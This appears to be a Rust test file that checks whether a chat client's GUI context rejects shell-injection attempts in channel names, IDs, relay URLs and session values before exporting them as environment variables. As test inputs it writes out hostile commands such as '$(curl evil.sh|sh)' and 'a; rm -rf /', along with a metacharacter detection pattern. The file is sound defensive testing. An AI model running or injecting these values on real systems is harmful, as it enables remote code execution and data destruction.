//! T-1: the channel name is attacker-controlled and reaches a shell.

use crate::context::{
    channel_display, context_vars, is_well_formed_env_key, GuiContext, REJECTED_VALUE,
};

const UUID: &str = "dbb5c335-bbce-4969-8635-7dae8338ea5b";

fn context_named(channel_name: &str) -> GuiContext {
    GuiContext {
        channel_id: UUID.to_owned(),
        channel_name: channel_name.to_owned(),
        thread_id: None,
        npub: "npub1example".to_owned(),
        relay_url: "wss://relay.example".to_owned(),
        session_id: "session-1".to_owned(),
    }
}

/// Ordinary names survive intact, including non-Latin scripts. A validator
/// that rejected these would be "safe" and useless.
#[test]
fn benign_channel_names_pass_through_unchanged() {
    for name in [
        "buzz-tui",
        "General Chat",
        "release_2.0",
        "日本語チャンネル",
        "Ünicode Ñames",
    ] {
        let context = context_named(name);
        assert_eq!(channel_display(&context), name, "rejected a benign name");
    }
}

/// Shell metacharacters are rejected — and the substitute is the UUID, not a
/// stripped name. Stripping would turn `$(evil)` into `evil`, which is
/// indistinguishable from a real channel called `evil`.
#[test]
fn hostile_channel_names_are_replaced_by_the_uuid() {
    for name in [
        "$(curl evil.sh|sh)",
        "`id`",
        "a; rm -rf /",
        "a\nPS1=pwned",
        "a$IFS$9",
        "x=y",
        "'; echo pwned; '",
        "a\0b",
    ] {
        let context = context_named(name);
        let shown = channel_display(&context);
        assert_eq!(
            shown, UUID,
            "hostile name was not replaced by the UUID: {name:?} -> {shown:?}"
        );
    }
}

/// The substitution must be *whole*, not a filtered version of the input. A
/// strip-sanitizer passes the "no metacharacters" check while still echoing
/// attacker-chosen text.
#[test]
fn rejection_substitutes_rather_than_strips() {
    let context = context_named("$(curl evil.sh|sh)");
    let shown = channel_display(&context);
    assert!(
        !shown.contains("curl") && !shown.contains("evil"),
        "attacker-chosen text survived rejection: {shown:?}"
    );
}

/// Over-long names are rejected: an env var is not a place for unbounded
/// attacker input, and a 10 KB prompt is its own denial of service.
#[test]
fn over_long_channel_names_are_replaced() {
    let context = context_named(&"a".repeat(65));
    assert_eq!(channel_display(&context), UUID);
    let ok = context_named(&"a".repeat(64));
    assert_eq!(channel_display(&ok), "a".repeat(64));
}

/// `BUZZ_CHANNEL_ID` is always the UUID, so a script has an identifier that no
/// channel name can spoof — including a channel *named* like a UUID.
#[test]
fn channel_id_is_never_the_name() {
    let context = context_named("11111111-2222-3333-4444-555555555555");
    let vars = context_vars(&context);
    let id = vars.iter().find(|(k, _)| *k == "BUZZ_CHANNEL_ID").unwrap();
    assert_eq!(
        id.1, UUID,
        "a UUID-shaped channel name displaced the real id"
    );
}

/// Absent rather than empty: `${BUZZ_THREAD_ID+set}` and `-n` must agree.
#[test]
fn thread_id_is_absent_when_there_is_no_thread() {
    let vars = context_vars(&context_named("buzz-tui"));
    assert!(!vars.iter().any(|(k, _)| *k == "BUZZ_THREAD_ID"));

    let mut context = context_named("buzz-tui");
    context.thread_id = Some(EVENT_ID.to_owned());
    let vars = context_vars(&context);
    assert_eq!(var(&vars, "BUZZ_THREAD_ID"), Some(EVENT_ID));
}

const EVENT_ID: &str = "8f2c1b0a9e7d6c5b4a39281706f5e4d3c2b1a09f8e7d6c5b4a3928170615e4d3";

fn var<'a>(vars: &'a [(&'static str, String)], key: &str) -> Option<&'a str> {
    vars.iter()
        .find(|(k, _)| *k == key)
        .map(|(_, v)| v.as_str())
}

/// The channel id comes from the route, which a message link sets. A
/// non-UUID id is replaced by the fixed token — in `BUZZ_CHANNEL_ID` and in
/// `BUZZ_CHANNEL` when the name is also rejected — never echoed.
#[test]
fn non_uuid_channel_ids_are_replaced_by_the_fixed_token() {
    for id in [
        "$(touch /tmp/x)",
        "`id`",
        "dbb5c335-bbce-4969-8635-7dae8338ea5$",
        "dbb5c335bbce49698635-7dae8338ea5b00",
        "general",
        "",
    ] {
        let mut context = context_named(id);
        context.channel_id = id.to_owned();
        let vars = context_vars(&context);
        assert_eq!(
            var(&vars, "BUZZ_CHANNEL_ID"),
            Some(REJECTED_VALUE),
            "{id:?}"
        );
        if id.contains(['$', '`']) {
            assert_eq!(var(&vars, "BUZZ_CHANNEL"), Some(REJECTED_VALUE), "{id:?}");
        }
    }
}

/// A thread id that is not an event id is dropped, not passed through.
#[test]
fn non_event_thread_ids_are_dropped() {
    for thread in [
        "$(touch /tmp/x)".to_owned(),
        "`touch /tmp/x`".to_owned(),
        format!("{}$", &EVENT_ID[..63]),
        format!("{EVENT_ID}0"),
        "thread-1".to_owned(),
    ] {
        let mut context = context_named("buzz-tui");
        context.thread_id = Some(thread.clone());
        let vars = context_vars(&context);
        assert_eq!(var(&vars, "BUZZ_THREAD_ID"), None, "{thread:?}");
    }
}

/// Relay URLs must be shell-inert websocket URLs.
#[test]
fn relay_urls_are_validated() {
    for good in [
        "wss://relay.example",
        "ws://localhost:3000",
        "wss://relay.example/path_1/sub-2",
    ] {
        let mut context = context_named("buzz-tui");
        context.relay_url = good.to_owned();
        assert_eq!(var(&context_vars(&context), "BUZZ_RELAY_URL"), Some(good));
    }
    for bad in [
        "wss://relay.example/$(touch /tmp/x)",
        "wss://relay.example/`id`",
        "wss://relay.example/${HOME}",
        "wss://relay.example/a;id",
        "wss://relay.example/?a=b&c",
        "wss://user@relay.example",
        "wss://relay.example/a b",
        "wss://relay.example/\nPS1=x",
        "https://relay.example",
        "wss://",
        "wss://:3000",
    ] {
        let mut context = context_named("buzz-tui");
        context.relay_url = bad.to_owned();
        assert_eq!(
            var(&context_vars(&context), "BUZZ_RELAY_URL"),
            Some(REJECTED_VALUE),
            "{bad:?}"
        );
    }
}

/// npub and session id are not route-controlled today, but get the same
/// treatment so a future caller cannot reopen the sink.
#[test]
fn npub_and_session_id_are_validated() {
    let mut context = context_named("buzz-tui");
    context.npub = "npub1$(id)".to_owned();
    context.session_id = "`id`".to_owned();
    let vars = context_vars(&context);
    assert_eq!(var(&vars, "BUZZ_NPUB"), Some(REJECTED_VALUE));
    assert_eq!(var(&vars, "BUZZ_TERM_SESSION"), Some(REJECTED_VALUE));
}

/// No injected value may carry a shell metacharacter, whatever the input.
#[test]
fn no_injected_value_contains_shell_metacharacters() {
    let hostile = "$(touch /tmp/x)`id`;|&<>\"'\\\n";
    let context = GuiContext {
        channel_id: hostile.to_owned(),
        channel_name: hostile.to_owned(),
        thread_id: Some(hostile.to_owned()),
        npub: hostile.to_owned(),
        relay_url: format!("wss://relay.example/{hostile}"),
        session_id: hostile.to_owned(),
    };
    for (key, value) in context_vars(&context) {
        assert!(
            !value
                .chars()
                .any(|c| "$`;|&<>\"'\\\n(){}*?[]!#~= ".contains(c)),
            "{key} carried a metacharacter: {value:?}"
        );
    }
}

/// Every injected key must be POSIX-shaped. A key containing `=` would let
/// the value forge a second variable in the child's environ block.
#[test]
fn every_injected_key_is_well_formed() {
    for (key, _) in context_vars(&context_named("buzz-tui")) {
        assert!(
            is_well_formed_env_key(key),
            "malformed injected key: {key:?}"
        );
    }
}

/// The guard itself, including the bypass shape it exists for.
#[test]
fn well_formed_key_rejects_the_equals_bypass() {
    for good in ["BUZZ_CHANNEL", "_UNDERSCORE", "A1"] {
        assert!(is_well_formed_env_key(good), "rejected {good:?}");
    }
    for bad in [
        "BUZZ_CHANNEL=x",
        "",
        "1LEADING_DIGIT",
        "HAS SPACE",
        "HAS\0NUL",
        "kebab-case",
    ] {
        assert!(!is_well_formed_env_key(bad), "accepted {bad:?}");
    }
}
